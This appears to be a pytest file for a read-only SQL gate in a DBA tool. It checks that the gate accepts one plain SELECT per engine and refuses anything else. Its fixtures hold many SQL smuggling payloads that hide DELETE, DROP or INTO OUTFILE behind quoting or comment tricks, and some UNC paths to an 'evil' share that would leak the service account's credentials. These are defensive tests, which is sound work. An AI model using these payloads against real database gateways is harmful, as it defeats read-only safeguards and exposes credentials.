"""run-select runs one SELECT, read as the engine that runs it reads it (2.7.0.33).

Why it matters: the check took strings and comments out with one pattern for every engine. ``SELECT [a'b] FROM t DELETE
FROM u COMMIT SELECT '1'`` was one SELECT to that pattern and three statements to SQL Server, and the COMMIT in it
outlives the rollback every run ends with. The operator, 2026-12-22: *trim it, upper it, it must have SELECT at its head,
and catch what may be DML or DDL* - and, of DECLARE and WITH: *ban them, it must run as a select*.

What holds now: SELECT is the first word; no WITH query anywhere; a write hidden behind another engine's quotes, a
number, a GO line or a comment is seen; an ordinary SELECT that only holds such a word in a string or a name still runs.
"""

from __future__ import annotations

import pytest

from dbabrain.lib.mcp_tools import read_only_request
from dbabrain.lib.read_only_sql import ReadOnlyRefusal
from dbabrain.lib.sql_reading import ENGINES, one_select, statement


@pytest.mark.parametrize("sql", ["  select 1  ", "SELECT 1;", "\n\tSelect 1\n;\n", "-- why\nSELECT 1", "/* why */ SELECT 1"])
@pytest.mark.parametrize("engine", ENGINES)
def test_a_select_in_any_case_and_spacing_runs_trimmed(sql, engine):
    assert one_select(sql, engine) == sql.strip().rstrip(";").strip()


@pytest.mark.parametrize("sql", [
    "WITH a AS (SELECT 1 x) SELECT * FROM a", "DECLARE @a int = 1; SELECT @a", "SET NOCOUNT ON; SELECT 1", "VALUES (1)",
    "(SELECT 1)", "(((", "EXEC sp_who", "SELECTED 1", "SEL/**/ECT 1", "TABLE t", "EXPLAIN SELECT 1", "x SELECT 1",
])
@pytest.mark.parametrize("engine", ENGINES)
def test_anything_whose_first_word_is_not_select_is_refused(sql, engine):
    with pytest.raises(ReadOnlyRefusal, match="starts with SELECT"):
        one_select(sql, engine)


@pytest.mark.parametrize("sql", ["", "  ;; ", "-- only a comment", None])
def test_nothing_to_run_is_refused(sql):
    with pytest.raises(ReadOnlyRefusal):
        one_select(sql, "sqlserver")


@pytest.mark.parametrize("sql", [
    "SELECT * FROM (WITH a AS (SELECT 1 x) SELECT * FROM a) b",
    "SELECT * FROM (WITH RECURSIVE a(n) AS (SELECT 1) SELECT * FROM a) b",
    "SELECT * FROM (with \"a b\" (x, y) as (SELECT 1, 2) SELECT 1) b",
])
def test_a_with_query_inside_a_subquery_is_refused_too(sql):
    with pytest.raises(ReadOnlyRefusal, match="WITH query"):
        one_select(sql, "postgresql")


@pytest.mark.parametrize("engine, sql", [
    # A quote inside another engine's quotes: the rest stood in what the check took for a string.
    ("sqlserver", "SELECT [a'b] FROM t DELETE FROM u COMMIT SELECT '1'"),
    ("mysql", "SELECT `a'b` FROM t; DELETE FROM u WHERE x = '1'"),
    ("mysql", "SELECT 'a\\'', 1; DELETE FROM u -- '"),
    ("oracle", "SELECT q'[a'b]' FROM dual; DELETE FROM u WHERE x = '1'"),
    ("oracle", "SELECT nq'{a'b}' FROM dual; DELETE FROM u WHERE x = '1'"),
    ("postgresql", "SELECT E'\\'', 1; DROP TABLE t --'"),
    ("postgresql", "SELECT $a$ ' $a$; DROP TABLE t -- '"),
    ("postgresql", "SELECT 1$a$ ' $a$; DROP TABLE t -- '"),
    # A plain string and a backslash: a setting of the server decides, so both ways have to pass.
    ("postgresql", "SELECT 'a\\'; DROP TABLE t --'"),
    ("postgresql", "SELECT 'a\\'', 1; DROP TABLE t --'"),
    # No ; is needed between two statements, and a number ends where a word begins.
    ("sqlserver", "SELECT 1 DROP TABLE t"),
    ("sqlserver", "SELECT 1DELETE FROM t"),
    ("sqlserver", "SELECT 1eDELETE FROM t"),
    ("sqlserver", "SELECT 0x1DELETE FROM t"),
    ("sqlserver", "SELECT $1DELETE FROM t"),
    ("sqlserver", "SELECT 1 WRITETEXT t.c @p 'x'"),
    ("sqlserver", "SELECT 1 REVERT"),
    ("sqlserver", "SELECT 1 DISABLE TRIGGER x ON t"),
    ("sqlserver", "SELECT 1 WHILE 1 = 1 PRINT 'x'"),
    ("sqlserver", "SELECT a FROM t COMMIT"),
    # Comments that end elsewhere on this engine, or run.
    ("oracle", "SELECT 1 /* /* */ FROM t; DELETE FROM t -- */"),
    ("sqlserver", "SELECT 1 -- x\r DELETE FROM t"),
    ("sqlserver", "SELECT 1 -- x\u2028DELETE FROM t"),
    ("mysql", "SELECT 1 /*! INTO OUTFILE '/tmp/x' */"),
    ("mysql", "SELECT 1 # '\n INTO OUTFILE '/tmp/x'"),
    ("mysql", "SELECT 5--1 INTO OUTFILE '/tmp/x'"),
    # What another engine takes for a comment or a quote, and this one does not.
    ("sqlserver", "SELECT $$ DELETE FROM t WHERE a = $$"),
    ("oracle", "SELECT a$$b INTO x FROM t$$c"),
    # A row lock, a new table, a sequence, a write in a subquery.
    ("oracle", "SELECT * FROM t FOR UPDATE"),
    ("sqlserver", "SELECT * INTO x FROM t"),
    ("sqlserver", "SELECT NEXT VALUE FOR dbo.s"),
    ("oracle", "SELECT s.nextval FROM dual"),
    ("oracle", "SELECT s.\"NEXTVAL\" FROM dual"),
    ("sqlserver", "SELECT * FROM [OPENQUERY](a, 'DELETE t') EXEC('x')"),
    # A statement handed over as text, which no check reads (2.7.0.63, the review of 2026-12-22 M-04).
    ("postgresql", "SELECT * FROM crosstab('select 1, 2, pg_reload_conf()') AS t(a int, b int)"),
    ("postgresql", "SELECT ts_rewrite('a'::tsquery, 'select a, b from t')"),
    ("postgresql", "SELECT * FROM \"connectby\"('t', 'a', 'b', '1', 0) AS x(a int)"),
    ("oracle", "SELECT dbms_sqlhash.gethash('select 1 from dual', 2) FROM dual"),
    ("oracle", "SELECT dbms_xslprocessor.read2clob('D', 'f') FROM dual"),
    # A path to another machine: the instance signs in there with its service account.
    ("sqlserver", "SELECT * FROM sys.fn_get_audit_file('\\\\evil\\share\\a.sqlaudit', DEFAULT, DEFAULT)"),
    ("sqlserver", "SELECT * FROM sys.fn_xe_file_target_read_file(N' //evil/share/x.xel', NULL, NULL, NULL)"),
    ("sqlserver", "SELECT * FROM sys.[dm_os_file_exists]/**/('\\\\evil\\share')"),
    # A path put together, or a call hidden behind a quote inside a bracketed name.
    ("sqlserver", "SELECT * FROM sys.fn_trace_gettable('\\' + '\\evil\\share\\t.trc', 1)"),
    ("sqlserver", "SELECT * FROM sys.fn_trace_gettable((SELECT TOP 1 path FROM sys.traces), 1)"),
    ("sqlserver", "SELECT [a'b], x FROM sys.fn_get_audit_file('\\\\evil\\s\\a', DEFAULT, DEFAULT) WHERE x = 'c'"),
])
def test_a_write_hidden_from_a_plain_reading_is_refused(engine, sql):
    with pytest.raises(ReadOnlyRefusal):
        one_select(sql, engine)


@pytest.mark.parametrize("sql", [
    "SELECT * FROM sys.fn_get_audit_file('D:\\audit\\*.sqlaudit', DEFAULT, DEFAULT)",
    "SELECT * FROM sys.fn_trace_gettable(N'C:\\log.trc', DEFAULT) -- it''s ours",
    "SELECT 'fn_get_audit_file(''\\\\x'')' AS said",
])
def test_a_dba_still_reads_the_servers_own_audit_and_trace_files(sql):
    assert one_select(sql, "sqlserver") == sql


@pytest.mark.parametrize("sql", ["SELECT 1\nGO\nmyproc", "SELECT 1\n go \nDROP TABLE t", "SELECT '\nGO\nDELETE FROM t\n--'"])
@pytest.mark.parametrize("engine", ENGINES)
def test_a_go_line_is_refused_on_every_engine_in_a_string_too(sql, engine):
    with pytest.raises(ReadOnlyRefusal, match="GO line"):
        one_select(sql, engine)


@pytest.mark.parametrize("sql", ["SELECT 'a", "SELECT [a", "SELECT \"a", "SELECT 1 /* a", "SELECT 1\x00"])
def test_a_text_that_does_not_close_what_it_opens_is_refused(sql):
    with pytest.raises(ReadOnlyRefusal):
        one_select(sql, "sqlserver")


@pytest.mark.parametrize("engine, sql", [
    ("sqlserver", "SELECT [delete], [print], updated_at, 'DROP TABLE t; it''s' AS s FROM dbo.t WITH (NOLOCK)"),
    ("sqlserver", "SELECT TOP (5) WITH TIES a FROM t ORDER BY a"),
    ("sqlserver", "SELECT a FROM t ORDER BY a OFFSET 0 ROWS FETCH NEXT 5 ROWS ONLY"),
    ("sqlserver", "SELECT 1 /* /* */ DELETE FROM t -- */"),
    ("sqlserver", "SELECT CASE WHEN 1 = 1 THEN 'C:\\' ELSE 'x' END, 1e5, 0xFF"),
    ("sqlserver", "SELECT s.a FROM (SELECT 1 AS a UNION ALL SELECT 2) s"),
    ("oracle", "SELECT sid FROM v$lock WHERE q'[it's; DELETE]' IS NOT NULL"),
    ("postgresql", "SELECT a FROM t WHERE a LIKE 'x\\_%' ESCAPE '\\' AND b = 'c'"),
    ("postgresql", "SELECT now() AT TIME ZONE 'UTC', $$it's; DROP$$, E'it\\'s', x::timestamp with time zone FROM t"),
    ("mysql", "SELECT `update`, 5 - 1, 'it''s' FROM t # done"),
    ("mysql", "SELECT 'it\\'s' FROM t"),
])
def test_an_ordinary_select_holding_such_words_in_strings_and_names_runs(engine, sql):
    assert one_select(sql, engine) == sql


def test_an_engine_that_is_not_known_is_refused_not_guessed():
    for engine in ("", "db2", "mssql"):
        with pytest.raises(ReadOnlyRefusal, match="no way to read SQL"):
            statement("SELECT 1", engine)


@pytest.mark.parametrize("extra", [{"prelude": "DECLARE @a int = ?;"}, {"define": {"T": "x"}}, {"defines": {"T": "x"}},
                                   {"sql_text": "SELECT 1\nDEFINE W = DROP\n, '&W'"}])
def test_nothing_is_put_beside_or_into_the_statement(extra):
    with pytest.raises(ReadOnlyRefusal):
        read_only_request({"server_id": "SRV", "sql_text": "SELECT 1", **extra}, "oracle")


def test_the_text_that_runs_is_the_text_that_was_read():
    assert one_select("SELECT 1 -- a\r\n, 2;", "sqlserver") == "SELECT 1 -- a\n, 2"
